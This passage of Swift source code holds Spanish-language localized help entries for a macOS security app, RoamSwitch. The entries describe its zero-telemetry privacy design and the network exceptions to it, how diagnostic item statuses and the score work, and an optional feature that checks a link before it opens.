                id: "faq_zero_telemetry",
                title: "Diseño de privacidad Zero Telemetry",
                summary: "RoamSwitch y su servidor MCP nunca envían resultados de auditoría, URL, información de puertos, registros o contenido de archivos a servidores externos. El único tráfico de red son las excepciones explícitas siguientes.",
                details: """
                • Totalmente local: la auditoría de seguridad, la supervisión de puertos, el análisis de enlaces, la auditoría de secretos, la auditoría de registros, el análisis antivirus y la comunicación MCP permanecen todos en el dispositivo.
                • Excepciones:
                  - La activación y desactivación de licencia (solo cuando actúas) y la apertura de la página de compra
                  - Las comprobaciones de actualización de la app (Sparkle)
                  - Las actualizaciones de definiciones de ClamAV (`freshclam`)
                  - La comprobación manual de enlaces (solo cuando la ejecuta: una solicitud HEAD a la URL introducida y a los destinos de sus redirecciones; para una dirección de correo, también consultas DNS de los registros MX, SPF y DMARC del dominio; no se envía nada a una API de análisis ni al desarrollador)
                  - La herramienta MCP `audit_url_safety`, solo si activa sus comprobaciones de red en la ventana de comprobación de enlaces (desactivado de forma predeterminada): las mismas solicitudes HEAD y consultas DNS que la comprobación manual, para enlaces que entrega una IA, nunca hacia una dirección interna
                  - Una solicitud HEAD a un acortador cuando se pulsa un enlace corto (22 nombres) con «Comprobar un enlace antes de abrirlo» (Pro, desactivado por defecto): solo lee el destino, nunca se conecta a esa página, no registra ni la URL ni el destino y no envía nada al desarrollador
                  - Las descargas de la lista de amenazas de la Protección de enlaces, los mapas de CVE de paquetes, y los mapas de CVE de vulnerabilidades (la lista cada día, los mapas aproximadamente una vez por semana; solo en recepción, verificados por firma, sin enviar identificadores; la actualización automática de la Protección de enlaces puede desactivarse)
                  - El tráfico normal hacia los proveedores de VPN y DNS seguro que configures
                  - Las sondas no destructivas de la verificación activa de vulnerabilidades hacia 127.0.0.1 (este propio Mac)
                  - La verificación de firmas de npm (opt-in, solo Pro) contacta con registry.npmjs.org al ejecutarse
                • No existe en ningún lugar del código telemetría ni recopilación de uso. Incluso el recordatorio de aprobación del asistente funciona solo a partir de un contador en el dispositivo.
                • Comprobación de los datos descargados: el feed de amenazas, los mapas de CVE y las reglas web solo se usan tras verificar su manifiesto firmado (manifest). No se usa un manifiesto con fecha de más de 60 días atrás o de más de un día en el futuro, ni una versión más antigua que la instalada. La clave de firma se puede cambiar y revocar mediante el manifiesto, y no se acepta una firma hecha con una clave revocada o caducada. El asistente con privilegios vuelve a comprobar la lista de enlaces con su propio estado. Estas comprobaciones no envían nada.
                """,
                recommendation: "Es seguro de usar en entornos empresariales altamente confidenciales y configuraciones de desarrollo personales sin preocuparte por fugas de datos."
            ),
            LocalizedEntry(
                id: "feat_diagnostic_statuses",
                title: "Estados de los elementos del diagnóstico (superado, no superado, no concluyente, no aplicable) y qué significa la puntuación",
                summary: "Cada elemento del diagnóstico de seguridad está superado, no superado (a corregir), no concluyente o no aplicable. Los no concluyentes y no aplicables no cuentan como superados ni como no superados y no entran en la puntuación. La puntuación es la proporción de elementos superados entre los que se pudieron juzgar.",
                details: """
                • Superado significa que se cumple el estándar; no superado significa que no se cumple, y trae un consejo de mejora.
                • No concluyente significa que no se pudo emitir un juicio fiable en este Mac; no es un fallo. El motivo se da como un código independiente del idioma (`inconclusiveReason` en get_security_report, `reason` en verify_security_findings). helper_unavailable: el asistente con privilegios no está conectado, por lo que no se puede leer un elemento que requiere root, como la auditoría de sudoers. location_unavailable: la lectura del Wi-Fi requiere el permiso de ubicación. gateway_unknown y no_baseline: la comprobación de ARP no tiene puerta de enlace predeterminada o no tiene una referencia de confianza con la que comparar. tool_failed: falló un comando usado para la comprobación (la lista de puertos abiertos, por ejemplo). not_verifiable: el ajuste no tiene la forma estándar y no se puede decir si está activado o desactivado (una configuración SIP personalizada, por ejemplo). not_measured: aún no medido.
                • No aplicable significa que el elemento no se aplica en esta situación (una protección desactivada a propósito en una red de confianza, por ejemplo).
                • Puntuación = elementos superados ÷ elementos juzgados (superados + no superados), más las protecciones que activa el preajuste de los ajustes. Los elementos que no se pudieron leer no aparecen en la puntuación; reduzca primero los no concluyentes antes de leerla.
                """,
                recommendation: "Elimine la causa que nombra el código de motivo: conecte el asistente con privilegios, conceda a RoamSwitch el permiso de ubicación para leer el Wi-Fi y actualice el diagnóstico. Con MCP, pase checkIds a verify_security_findings para reevaluar solo esos elementos."
            ),
            LocalizedEntry(
                id: "feat_open_url_check",
                title: "Comprobación antes de abrir un enlace (cambia el navegador web predeterminado) (Pro)",
                summary: "Un enlace pulsado en cualquier aplicación (correo, PDF, chat) se comprueba con la URL completa, ruta y consulta incluidas, antes de que el navegador lo abra. Solo un enlace sospechoso muestra antes una ventana; los demás van directamente al navegador que era el predeterminado. Desactivado por defecto.",
                details: """
                • Al activarlo, RoamSwitch pasa a ser el navegador web predeterminado (macOS pide confirmación). El navegador anterior se recuerda y se restaura al desactivarlo.
                • El análisis es el del comprobador manual de enlaces (la lista de amenazas de este Mac, un parecido con una marca conocida, un subdominio engañoso, un dominio de nivel superior de riesgo). Con los mismos veredictos que la protección de enlaces (permitir, advertir, bloquear), solo un enlace con advertencia o bloqueo muestra una ventana. La respuesta por defecto es «No abrir».
                • Sin Pro (una licencia caducada, por ejemplo) no se pregunta nada y todos los enlaces pasan al navegador anterior.
                • Un enlace en el que el análisis no encuentra nada también se compara con la lista de rutas de este Mac (URL completas de páginas de phishing). La comparación solo lee un archivo local.
                • Para un enlace corto (22 nombres) se envía una solicitud HEAD al acortador para leer el destino, y se evalúa esa página. Si está marcada, el primer motivo de la ventana nombra su host. Si no se conoce el destino (sin conexión, un acortador que no responde con una redirección), se evalúa el enlace corto como antes.
                • No se lee el texto de un correo, ni se ve un enlace que una app abre en su navegador integrado. La única conexión es esa solicitud HEAD al acortador de un enlace corto: nunca se conecta a la página de destino, no registra ni la URL ni el destino y no envía nada al desarrollador. Los demás enlaces no causan ninguna conexión.
                """,
                recommendation: "Actívelo o desactívelo con «Comprobar un enlace antes de abrirlo (Pro)…» en el menú Protección contra malware. También puede elegir usted mismo el navegador web predeterminado en Ajustes del Sistema > Escritorio y Dock. Un preajuste no cambia este ajuste por sí solo."
            ),
        ]
    }
}
